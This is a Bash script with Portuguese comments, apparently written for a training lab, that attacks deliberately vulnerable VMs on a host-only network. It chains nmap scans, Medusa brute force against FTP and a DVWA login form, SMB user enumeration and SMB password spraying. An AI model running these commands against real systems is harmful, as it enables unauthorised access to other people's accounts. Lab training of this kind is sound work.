#!/bin/bash
# =====================================================================
# Script de apoio - Laboratorio de Forca Bruta (Kali Linux + Medusa)
# Uso EXCLUSIVO em ambiente de laboratorio isolado (rede host-only),
# contra VMs propositalmente vulneraveis (Metasploitable2 / DVWA).
# NAO utilize contra sistemas que nao sejam de sua propriedade ou para
# os quais voce nao tenha autorizacao explicita.
# =====================================================================

set -e

ALVO_METASPLOITABLE="192.168.56.102"   # ajuste para o IP real da sua VM
ALVO_DVWA="192.168.56.102"             # DVWA geralmente roda na mesma VM (XAMPP/Metasploitable) ou em outra VM
WORDLIST_USERS="./wordlists/usuarios.txt"
WORDLIST_PASS="./wordlists/senhas.txt"

echo "[+] 1. Descoberta de hosts na rede host-only"
nmap -sn 192.168.56.0/24

echo "[+] 2. Scan de portas e servicos no alvo"
nmap -sV -p 21,22,80,139,445 "$ALVO_METASPLOITABLE"

echo "[+] 3. Forca bruta em FTP com Medusa"
medusa -h "$ALVO_METASPLOITABLE" \
       -U "$WORDLIST_USERS" \
       -P "$WORDLIST_PASS" \
       -M ftp \
       -t 4 \
       -f

echo "[+] 4. Forca bruta em formulario web (DVWA - Brute Force) com Medusa"
# Antes de rodar, capture no Burp/DevTools os parametros do formulario de login
# e o cookie de sessao (PHPSESSID) + security level = low.
medusa -h "$ALVO_DVWA" \
       -U "$WORDLIST_USERS" \
       -P "$WORDLIST_PASS" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"Login failed" \
       -t 4

echo "[+] 5. Enumeracao de usuarios SMB"
enum4linux -U "$ALVO_METASPLOITABLE" | tee smb_enum.txt

echo "[+] 6. Password spraying em SMB com Medusa"
medusa -h "$ALVO_METASPLOITABLE" \
       -U "$WORDLIST_USERS" \
       -p "123456" \
       -M smbnt \
       -t 4

echo "[+] Testes concluidos. Verifique as saidas acima e registre evidencias em /images."
